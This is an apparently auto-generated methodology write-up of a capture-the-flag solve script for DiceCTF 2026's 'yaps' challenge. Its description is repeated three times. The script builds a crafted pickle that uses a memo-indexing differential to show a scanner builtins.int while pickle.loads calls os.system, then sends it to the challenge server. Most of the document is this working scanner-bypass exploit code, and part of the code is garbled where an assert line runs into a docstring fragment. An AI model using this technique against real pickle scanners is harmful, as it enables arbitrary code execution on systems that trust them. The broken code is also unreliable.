# yaps

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1B073FE9B2B9B71E`
> Repository: dicegang/dicectf-quals-2026-challenges
> Original path: misc/yaps/solve.py
> Source: https://github.com/dicegang/dicectf-quals-2026-challenges/blob/308891d205d5d16329b0c0e888f430f73b35d54b/misc/yaps/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Dicectf Quals 2026 Challenges
**Difficulty:** 

## Description

Exploit for YAPS (Yet Another Pickle Scanner) CTF challenge.

Python 3.15 memo_len differential:
- C pickle: sparse PUT (to high indices) goes to memo_dict WITHOUT incrementing memo_len
- Pure Python pickle (scanner): PUT always increments len(memo)
- MEMOIZE uses memo_len (C) vs len(memo) (Python) as the index
- After sparse PUTs, MEMOIZE stores to DIFFERENT indices in C vs Python
- GET with the same index returns DIFFERENT values!

Scanner (Python) sees: STACK_GLOBAL("builtins", "int") -> whitelisted, safe
pickle.loads (C)  sees: STACK_GLOBAL("os", "system")   -> executes os.system!

## Concept

Exploit for YAPS (Yet Another Pickle Scanner) CTF challenge.

Python 3.15 memo_len differential:
- C pickle: sparse PUT (to high indices) goes to memo_dict WITHOUT incrementing memo_len
- Pure Python pickle (scanner): PUT always increments len(memo)
- MEMOIZE uses memo_len (C) vs len(memo) (Python) as the index
- After sparse PUTs, MEMOIZE stores to DIFFERENT indices in C vs Python
- GET with the same index returns DIFFERENT values!

Scanner (Python) sees: STACK_GLOBAL("builtins", "int") -> whitelisted, safe
pickle.loads (C)  sees: STACK_GLOBAL("os", "system")   -> executes os.system!

## Objective

Use the documented yaps script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- yaps
- miscellaneous
- Python

## Tools

python, strings

## Phases

### analysis: Review the documented script

Exploit for YAPS (Yet Another Pickle Scanner) CTF challenge.

Python 3.15 memo_len differential:
- C pickle: sparse PUT (to high indices) goes to memo_dict WITHOUT incrementing memo_len
- Pure Python pickle (scanner): PUT always increments len(memo)
- MEMOIZE uses memo_len (C) vs len(memo) (Python) as the index
- After sparse PUTs, MEMOIZE stores to DIFFERENT indices in C vs Python
- GET with the same index returns DIFFERENT values!

Scanner (Python) sees: STACK_GLOBAL("builtins", "int") -> whitelisted, safe
pickle.loads (C)  sees: STACK_GLOBAL("os", "system")   -> executes os.system!

**Expected:** The script's inputs and assumptions match the target.

### exploitation: yaps

Run the documented yaps script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
Exploit for YAPS (Yet Another Pickle Scanner) CTF challenge.

Python 3.15 memo_len differential:
- C pickle: sparse PUT (to high indices) goes to memo_dict WITHOUT incrementing memo_len
- Pure Python pickle (scanner): PUT always increments len(memo)
- MEMOIZE uses memo_len (C) vs len(memo) (Python) as the index
- After sparse PUTs, MEMOIZE stores to DIFFERENT indices in C vs Python
- GET with the same index returns DIFFERENT values!

Scanner (Python) sees: STACK_GLOBAL("builtins", "int") -> whitelisted, safe
pickle.loads (C)  sees: STACK_GLOBAL("os", "system")   -> executes os.system!
"""

import struct
import base64
import socket

# Pickle opcodes
PROTO             = b'\x80'
STACK_GLOBAL      = b'\x93'
REDUCE            = b'R'
STOP              = b'.'
POP               = b'0'
SHORT_BINUNICODE  = b'\x8c'
BINPUT            = b'q'
BINGET            = b'h'
MEMOIZE           = b'\x94'
TUPLE1            = b'\x85'

def short_binunicode(s):
    encoded = s.encode('utf-8')
    assert len(encoded)  memo_dict, len=0        PUT 100 -> memo[100], len=1
      PUT 101 -> memo_dict, len=0        PUT 101 -> memo[101], len=2
      MEMOIZE -> memo[0]="builtins"      MEMOIZE -> memo[2]="builtins"
      MEMOIZE -> memo[1]="int"           MEMOIZE -> memo[3]="int"
      MEMOIZE -> memo[2]="os"            MEMOIZE -> memo[4]="os"
      MEMOIZE -> memo[3]="system"        MEMOIZE -> memo[5]="system"

    GET 2: C -> "os",     Python -> "builtins"
    GET 3: C -> "system", Python -> "int"
    """
    data = (
        PROTO + b'\x04' +
        # Sparse PUTs to trigger memo_dict in C without incrementing memo_len
        short_binunicode("") +
        BINPUT + b'\x64' +        # PUT index 100
        POP +
        short_binunicode("") +
        BINPUT + b'\x65' +        # PUT index 101
        POP +
        # MEMOIZE safe strings (scanner sees these at indices 2,3)
        short_binunicode("builtins") +
        MEMOIZE + POP +
        short_binunicode("int") +
        MEMOIZE + POP +
        # MEMOIZE dangerous strings (C sees these at indices 2,3)
        short_binunicode("os") +
        MEMOIZE + POP +
        short_binunicode("system") +
        MEMOIZE + POP +
        # GET 2, GET 3 -> different values in C vs Python!
        BINGET + b'\x02' +        # C: "os",     Scanner: "builtins"
        BINGET + b'\x03' +        # C: "system", Scanner: "int"
        STACK_GLOBAL +             # C: os.system, Scanner: builtins.int
        short_binunicode(cmd) +
        TUPLE1 +
        REDUCE +
        STOP
    )
    return data

def send_pickle(data):
    encoded = base64.b64encode(data).decode()
    try:
        s = socket.socket()
        s.settimeout(10)
        s.connect(('yaps.chals.dicec.tf', 1337))
        resp = b''
        while b'> ' not in resp:
            chunk = s.recv(4096)
            if not chunk:
                break
            resp += chunk
        s.send(encoded.encode() + b'\n')
        resp = b''
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                resp += chunk
        except socket.timeout:
            pass
        s.close()
        return resp.decode(errors='replace')
    except Exception as e:
        return f"ERROR: {e}"

if __name__ == '__main__':
    print("[*] Building exploit pickle...")
    payload = build_exploit("cat /app/flag.txt")
    print(f"[*] Payload size: {len(payload)} bytes")
    print(f"[*] Hex: {payload.hex()}")
    print(f"[*] Base64: {base64.b64encode(payload).decode()}")
    print()
    print("[*] Sending to remote...")
    response = send_pickle(payload)
    print("[*] Response:")
    print(response)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `dicegang/dicectf-quals-2026-challenges`
- Path: `misc/yaps/solve.py`
- Commit: `308891d205d5d16329b0c0e888f430f73b35d54b`
- URL: https://github.com/dicegang/dicectf-quals-2026-challenges/blob/308891d205d5d16329b0c0e888f430f73b35d54b/misc/yaps/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
